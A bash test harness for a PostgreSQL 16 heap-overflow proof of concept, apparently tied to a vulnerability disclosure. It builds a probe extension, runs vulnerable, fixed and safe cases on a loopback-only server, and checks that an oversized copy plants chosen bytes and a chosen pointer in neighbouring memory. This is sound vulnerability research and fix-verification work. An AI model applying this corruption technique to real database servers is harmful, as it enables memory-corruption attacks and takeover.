#!/usr/bin/env bash
# Real PostgreSQL 16 palloc consumer for CVE-2026-119923.
# Builds the probe extension against the locally built PG 16.15, starts a
# loopback-only backend (127.0.0.1:15433), runs the vulnerable/fixed/safe
# cases and checks the evidence. No off-loopback traffic.
set -u
cd "$(dirname "$0")" || exit 2
root=$(cd .. && pwd)
bin="$root/install/bin"
data="$root/data"
sock="$root/sock"
evidence="$root/harness/evidence"
mkdir -p "$sock" "$evidence"

if [ ! -x "$bin/postgres" ] || [ ! -x "$bin/pg_config" ]; then
  echo "PostgreSQL 16 not built: extract postgresql-16.15.tar.bz2, configure --enable-debug, make, make install under $root" >&2
  exit 2
fi

make PG_CONFIG="$bin/pg_config" >"$evidence/build.log" 2>&1 || exit 2
make PG_CONFIG="$bin/pg_config" install >>"$evidence/build.log" 2>&1 || exit 2

rm -rf "$data"
"$bin/initdb" -D "$data" --auth=trust --no-locale --encoding=UTF8 \
  >"$evidence/initdb.log" 2>&1 || exit 2
cat >>"$data/postgresql.conf" <<EOF
listen_addresses = '127.0.0.1'
port = 15433
unix_socket_directories = '$sock'
shared_buffers = 16MB
logging_collector = off
EOF

"$bin/pg_ctl" -D "$data" -l "$root/postgres.log" -w \
  -o "-c listen_addresses=127.0.0.1 -p 15433 -k $sock" start \
  >"$evidence/start.log" 2>&1 || exit 2

out="$evidence/real-palloc-probe.txt"
"$bin/psql" -X -A -t -h 127.0.0.1 -p 15433 -d postgres \
  -v ON_ERROR_STOP=1 -f probe.sql >"$out" 2>&1
rc=$?
"$bin/pg_ctl" -D "$data" -m fast -w stop >>"$evidence/start.log" 2>&1
cat "$out"

fail=0
check() {
  if eval "$2"; then echo "PASS $1"; else echo "FAIL $1"; fail=1; fi
}
check "psql rc=0" "test $rc -eq 0"
check "real initStringInfo allocation 1024 with 1032-byte chunk" \
  "grep -q 'initial_maxlen=1024' \"$out\" && grep -q 'chunk_space=1032' \"$out\" && grep -q 'off=1032 changed=1024' \"$out\""
check "vulnerable 4096 copy keeps maxlen=1024" \
  "test \$(grep -c 'mode=vuln length=4096 payload_len=4096 copy=4096 initial_maxlen=1024 final_maxlen=1024' \"$out\") -eq 2"
check "first neighbour starts at data+1032" \
  "grep -q 'first_changed_off=1032 first_nb=0' \"$out\""
check "chosen bytes land byte-exact in real palloc neighbours" \
  "grep -q 'total_changed=3040 chosen_byte_mismatch=0' \"$out\""
check "marker A first wire byte de" \
  "grep -q 'pre=5a post=de wire=de' \"$out\""
check "marker B first wire byte 01" \
  "grep -q 'pre=5a post=01 wire=01' \"$out\""
check "shorter length clobbers fewer bytes" \
  "grep -q 'mode=vuln length=1050 payload_len=1050 copy=1050' \"$out\" && grep -q 'total_changed=18 chosen_byte_mismatch=0' \"$out\""
check "fixed control clean" \
  "grep -q 'mode=fixed length=4096 payload_len=4096 copy=4096 initial_maxlen=1024 final_maxlen=8192' \"$out\" && grep -q 'total_changed=0 chosen_byte_mismatch=0.*verdict=PASS' \"$out\""
check "safe short control clean" \
  "grep -q 'mode=safe length=512 payload_len=1024 copy=512' \"$out\""
check "parser-shaped neighbour is next option struct" \
  "grep -q 'chain mode=vuln length=4096 copy=4096 maxlen=1024 opts=5 changed_opts=3' \"$out\" && grep -q 'chain_opt.1. struct_off=1032 valdata_off=1040 next_off=1064' \"$out\""
check "chosen bytes form chosen pointer in real palloc" \
  "grep -q 'valdata_after=0xbebafecaefbeadde.*next_match=8' \"$out\" && grep -q 'chain verdict=POINTER_CONTROL_IN_REAL_PALLOC' \"$out\""
check "fixed chain control clean" \
  "grep -q 'chain mode=fixed length=4096 copy=4096 maxlen=8192 opts=5 changed_opts=0' \"$out\" && test \$(grep -c 'chain verdict=PASS' \"$out\") -eq 1"

if [ "$fail" -eq 0 ]; then echo "ALL CHECKS PASS"; exit 0; fi
echo "CHECKS FAILED"
exit 1
